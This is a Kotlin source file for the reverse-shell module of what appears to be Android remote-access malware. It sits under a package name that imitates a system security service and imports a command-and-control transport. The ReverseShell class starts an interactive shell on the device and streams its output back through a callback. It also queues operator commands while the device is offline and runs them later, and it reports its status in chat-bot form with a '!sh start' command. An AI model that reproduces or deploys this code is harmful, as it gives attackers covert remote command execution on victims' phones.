package com.android.security.services.service

import android.content.Context
import com.android.security.services.transport.C2Output
import kotlinx.coroutines.*
import java.io.*

enum class ShellState {
    IDLE, CONNECTING, ACTIVE, ERROR, CLOSED
}

data class ShellSession(
    val id: String,
    val state: ShellState,
    val startedAt: Long,
    val outputPrefix: String = "",
    val commandCount: Int = 0,
    val lastOutput: String = ""
)

class ReverseShell(private val context: Context) {

    private var activeSession: ShellSession? = null
    private var shellProcess: Process? = null
    private var shellReader: Thread? = null
    private var shellWriter: OutputStream? = null
    private var outputCallback: ((String) -> Unit)? = null
    private var commandQueue = mutableListOf<Pair<String, Long>>()
    @Volatile private var isProcessingQueue = false
    private var sessionScope: CoroutineScope? = null
    private var sessionJob: Job? = null
    private var currentDir: String = "/data/local/tmp"

    private val queuedCommands = mutableListOf<String>() // offline queue
    private var isOnline = false

    fun startSession(
        scope: CoroutineScope,
        shellType: String = "sh",
        onOutput: (String) -> Unit
    ): ShellSession {
        // Close any existing session
        closeSession()

        sessionScope = scope
        outputCallback = onOutput

        val sessionId = "sh-${System.currentTimeMillis().toString(36)}"

        try {
            val builder = ProcessBuilder()
            builder.command(shellType, "-i")  // interactive mode
            builder.redirectErrorStream(true)
            builder.directory(File(currentDir))

            shellProcess = builder.start()
            shellWriter = shellProcess?.outputStream

            // Read output in background thread
            val proc = shellProcess
            shellReader = Thread {
                run {
                    try {
                        val stream = proc?.inputStream ?: return@run
                        val reader = BufferedReader(InputStreamReader(stream))
                        var line: String?
                        while (Thread.currentThread().isAlive && proc?.isAlive == true) {
                            line = reader.readLine()
                            if (line != null) {
                                val finalLine = line
                                outputCallback?.invoke(finalLine)
                            } else {
                                break
                            }
                        }
                    } catch (_: Exception) {}
                }
            }.apply {
                name = "reverse-shell-reader-$sessionId"
                isDaemon = true
                start()
            }

            activeSession = ShellSession(
                id = sessionId,
                state = ShellState.ACTIVE,
                startedAt = System.currentTimeMillis(),
                outputPrefix = "[$sessionId] ",
                commandCount = 0
            )

            // Process queued commands
            processOfflineQueue()

        } catch (e: Exception) {
            activeSession = ShellSession(
                id = sessionId,
                state = ShellState.ERROR,
                startedAt = System.currentTimeMillis(),
                lastOutput = "Failed: ${e.message?.take(80) ?: "unknown"}"
            )
        }

        return activeSession!!
    }

    fun executeCommand(cmd: String): Boolean {
        val session = activeSession ?: return false
        if (session.state != ShellState.ACTIVE) return false

        return try {
            val writer = shellWriter ?: return false

            // Handle cd specially
            if (cmd.startsWith("cd ")) {
                val dir = cmd.substring(3).trim()
                try {
                    val f = File(dir)
                    if (f.isDirectory) {
                        currentDir = f.absolutePath
                        outputCallback?.invoke("")
                    } else {
                        outputCallback?.invoke("cd: $dir: No such directory")
                    }
                } catch (e: Exception) {
                    outputCallback?.invoke("cd: ${e.message?.take(50) ?: "error"}")
                }
                return true
            }

            writer.write("$cmd\n".toByteArray())
            writer.flush()
            activeSession = session.copy(commandCount = session.commandCount + 1)
            true
        } catch (e: Exception) {
            outputCallback?.invoke("Error: ${e.message?.take(50) ?: "write failed"}")
            false
        }
    }

    fun queueCommand(cmd: String) {
        synchronized(queuedCommands) {
            queuedCommands.add(cmd)
        }
    }

    fun setOnline(online: Boolean) {
        isOnline = online
        if (online) processOfflineQueue()
    }

    fun getQueuedCount(): Int = synchronized(queuedCommands) { queuedCommands.size }

    fun getSession(): ShellSession? = activeSession

    fun closeSession() {
        try { shellWriter?.close() } catch (_: Exception) {}
        try { shellProcess?.destroy() } catch (_: Exception) {}
        try { shellReader?.interrupt() } catch (_: Exception) {}
        shellProcess = null
        shellWriter = null
        shellReader = null

        activeSession = activeSession?.copy(state = ShellState.CLOSED)

        sessionJob?.cancel()
        sessionJob = null
        isProcessingQueue = false
    }

    fun updateOutputCallback(callback: (String) -> Unit) {
        outputCallback = callback
    }

    fun getStatusReport(): String {
        val session = activeSession
        if (session == null || session.state == ShellState.CLOSED) {
            val queued = synchronized(queuedCommands) { queuedCommands.size }
            return ":shell: **Reverse Shell**\n" +
                    "State: IDLE\n" +
                    "Queued: $queued commands\n" +
                    "Use `!sh start` to open a shell"
        }
        return ":shell: **Reverse Shell**\n" +
                "Session: ${session.id}\n" +
                "State: ${session.state.name}\n" +
                "Commands: ${session.commandCount}\n" +
                "Uptime: ${(System.currentTimeMillis() - session.startedAt) / 1000}s\n" +
                "Directory: $currentDir\n" +
                "Queued: ${synchronized(queuedCommands) { queuedCommands.size }}"
    }

    fun getCurrentDir(): String = currentDir

    fun setCurrentDir(dir: String) { currentDir = dir }

    private fun processOfflineQueue() {
        if (isProcessingQueue || !isOnline) return
        isProcessingQueue = true

        sessionJob = sessionScope?.launch {
            val batch: List<String>
            synchronized(queuedCommands) {
                batch = queuedCommands.toList()
                queuedCommands.clear()
            }
            for (cmd in batch) {
                executeCommand(cmd)
                delay(100)
            }
            isProcessingQueue = false
        }
    }
}
